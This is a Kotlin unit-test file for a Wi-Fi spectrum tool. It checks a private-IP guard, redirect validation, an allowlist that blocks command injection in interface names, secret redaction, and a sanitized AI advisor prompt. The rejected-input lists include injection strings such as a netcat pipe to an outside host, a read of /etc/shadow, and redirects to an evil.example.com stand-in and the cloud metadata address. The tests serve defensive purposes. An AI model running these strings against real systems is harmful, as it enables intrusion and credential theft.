package com.example.wifi

import com.example.data.network.DeviceType
import com.example.data.network.DeviceVendorProtocol
import com.example.data.wifi.WifiAccessPoint
import com.example.data.wifi.WifiBand
import com.example.data.wifi.WifiSecurityType
import com.example.data.wifi.remote.LanHttpRequest
import com.example.data.wifi.remote.PrivateIpGuard
import com.example.data.wifi.remote.PrivateLanHttpClient
import com.example.data.wifi.remote.RemoteNoiseFloorSnapshot
import com.example.data.wifi.remote.RemoteScanTarget
import com.example.data.wifi.remote.RemoteScanTransportPath
import com.example.data.wifi.remote.RemoteSecretSanitizer
import com.example.data.wifi.remote.SpectrumScanSource
import com.example.ui.wifi.WifiSpectrumUiState
import com.example.ui.wifi.WifiSpectrumViewModel
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

class PrivateIpGuardAndSecurityTest {

    @Test
    fun `accepts all valid RFC1918 private IPv4 ranges`() {
        val validPrivateIps = listOf(
            "10.0.0.1",
            "10.50.7.1",
            "10.255.255.254",
            "172.16.0.1",
            "172.24.10.5",
            "172.31.255.254",
            "192.168.0.1",
            "192.168.88.1",
            "192.168.255.254"
        )
        validPrivateIps.forEach { ip ->
            assertTrue("Expected $ip to be accepted", PrivateIpGuard.isPrivateRfc1918Ipv4(ip))
            assertEquals(ip, PrivateIpGuard.requirePrivateIpv4(ip))
        }
    }

    @Test
    fun `rejects public IPs loopback link-local CGNAT hostnames IPv6 and malformed inputs`() {
        val rejectedHosts = listOf(
            "8.8.8.8",
            "1.1.1.1",
            "172.15.255.254",
            "172.32.0.1",
            "127.0.0.1",
            "169.254.169.254", // cloud metadata / link-local
            "100.64.0.1",      // CGNAT
            "0.0.0.0",
            "224.0.0.1",       // multicast
            "255.255.255.255",
            "010.0.0.1",       // octal ambiguity
            "192.168.1.256",
            "example.com",
            "router.local",
            "::1",
            "fe80::1",
            "http://192.168.1.1",
            "192.168.1.1:80",
            ""
        )
        rejectedHosts.forEach { host ->
            assertFalse("Expected $host to be rejected", PrivateIpGuard.isPrivateRfc1918Ipv4(host))
            try {
                PrivateIpGuard.requirePrivateIpv4(host)
                fail("Expected SecurityException for $host")
            } catch (_: SecurityException) {
                // expected
            }
        }
    }

    @Test
    fun `rejects public IP request in PrivateLanHttpClient before opening socket`() {
        try {
            PrivateLanHttpClient.execute(
                LanHttpRequest(host = "8.8.8.8", port = 80, path = "/ubus")
            )
            fail("Expected SecurityException when calling PrivateLanHttpClient with public IP")
        } catch (_: SecurityException) {
            // expected
        }
    }

    @Test
    fun `validates redirect Location headers strictly inside RFC1918`() {
        assertTrue(PrivateIpGuard.isAllowedRedirectLocation("/status.cgi", "192.168.1.20"))
        assertTrue(PrivateIpGuard.isAllowedRedirectLocation("http://192.168.1.20/login.cgi", "192.168.1.20"))
        assertFalse(PrivateIpGuard.isAllowedRedirectLocation("http://8.8.8.8/steal", "192.168.1.20"))
        assertFalse(PrivateIpGuard.isAllowedRedirectLocation("https://evil.example.com/hook", "192.168.1.20"))
        assertFalse(PrivateIpGuard.isAllowedRedirectLocation("//8.8.8.8/bypass", "192.168.1.20"))
        assertFalse(PrivateIpGuard.isAllowedRedirectLocation("http://169.254.169.254/latest", "192.168.1.20"))
    }

    @Test
    fun `enforces strict allowlist regex on wireless interface names to block command injection`() {
        val validIfaces = listOf("wlan0", "wlan1", "phy0-ap0", "phy1-ap0", "ath0", "ath0.10", "ra0_5g", "wifi1")
        validIfaces.forEach { dev ->
            assertTrue("Expected $dev valid", PrivateIpGuard.isValidWirelessInterfaceName(dev))
            assertEquals(dev, PrivateIpGuard.requireSafeInterfaceName(dev))
        }

        val injectedIfaces = listOf(
            "wlan0; reboot",
            "wlan0 && cat /etc/shadow",
            "wlan0 | nc 1.2.3.4 4444",
            "\$(whoami)",
            "`id`",
            "../eth0",
            "wlan0' ; ls",
            "wlan0\" ; id",
            "wlan0\nid",
            "",
            "a".repeat(33)
        )
        injectedIfaces.forEach { bad ->
            assertFalse("Expected $bad rejected", PrivateIpGuard.isValidWirelessInterfaceName(bad))
            try {
                PrivateIpGuard.requireSafeInterfaceName(bad)
                fail("Expected SecurityException for injected interface $bad")
            } catch (_: SecurityException) {
                // expected
            }
        }
    }

    @Test
    fun `RemoteSecretSanitizer redacts passwords session tokens cookies and IPs`() {
        val raw = "Auth failed for password=MySecretPass99! ubus_rpc_session=a1b2c3d4e5f6 " +
            "Cookie: AIROS_SESSIONID=9988776655 at 192.168.88.20"
        val sanitized = RemoteSecretSanitizer.redactSecrets(
            rawText = raw,
            sensitiveTokens = listOf("MySecretPass99!", "a1b2c3d4e5f6"),
            redactIpAddresses = true
        )

        assertFalse(sanitized.contains("MySecretPass99!"))
        assertFalse(sanitized.contains("a1b2c3d4e5f6"))
        assertFalse(sanitized.contains("9988776655"))
        assertFalse(sanitized.contains("192.168.88.20"))
        assertTrue(sanitized.contains("<REDACTED>"))
        assertTrue(sanitized.contains("<PRIVATE_IP>"))
    }

    @Test
    fun `AI RF advisor prompt includes Noise Floor telemetry and NEVER leaks secrets or IP`() {
        val secretPassword = "UltraSecretTowerPassword!2026"
        val privateIp = "10.50.7.42"
        val username = "tower_root_admin"
        val fakeTarget = RemoteScanTarget(
            id = "dev_1",
            displayName = "Tower Sector 1",
            ipAddress = privateIp,
            vendor = DeviceVendorProtocol.OPENWRT_KASDA,
            deviceType = DeviceType.ACCESS_POINT,
            managementPort = 22,
            webManagementPort = 80,
            preferredInterface = "phy0-ap0",
            username = username,
            hasStoredPassword = true
        )
        val noiseSnapshot = RemoteNoiseFloorSnapshot(
            deviceName = "Tower Sector 1",
            vendor = DeviceVendorProtocol.OPENWRT_KASDA,
            interfaceName = "phy0-ap0",
            band = WifiBand.BAND_5_GHZ,
            noiseFloorDbm = -94,
            currentFrequencyMhz = 5180,
            currentChannel = 36,
            channelWidthMhz = 40,
            txCcqPercent = 96,
            neighborCount = 1,
            transportPath = RemoteScanTransportPath.DIRECT_LAN_HTTP
        )
        val state = WifiSpectrumUiState(
            scanSource = SpectrumScanSource.REMOTE_DEVICE,
            selectedBand = WifiBand.BAND_5_GHZ,
            selectedRemoteTarget = fakeTarget,
            remoteNoiseFloor = noiseSnapshot,
            filteredAccessPoints = listOf(
                WifiAccessPoint(
                    ssid = "NeighborNet",
                    bssid = "AA:BB:CC:11:22:33",
                    frequencyMhz = 5180,
                    channel = 36,
                    channelWidthMhz = 40,
                    rssiDbm = -68,
                    band = WifiBand.BAND_5_GHZ,
                    securityType = WifiSecurityType.WPA2,
                    capabilities = "[WPA2-PSK-CCMP]"
                )
            )
        )

        val prompt = WifiSpectrumViewModel.buildSanitizedAiRfPrompt(
            snapshot = state,
            sensitiveTokens = listOf(secretPassword, username, privateIp)
        )

        assertTrue("Prompt should contain real Noise Floor", prompt.contains("-94 dBm"))
        assertTrue("Prompt should contain CCQ", prompt.contains("96%"))
        assertFalse("Prompt must NEVER contain password", prompt.contains(secretPassword))
        assertFalse("Prompt must NEVER contain device IP", prompt.contains(privateIp))
        assertFalse("Prompt must NEVER contain username", prompt.contains(username))
        assertFalse("Prompt must NEVER contain BSSID MAC", prompt.contains("AA:BB:CC:11:22:33"))
    }
}
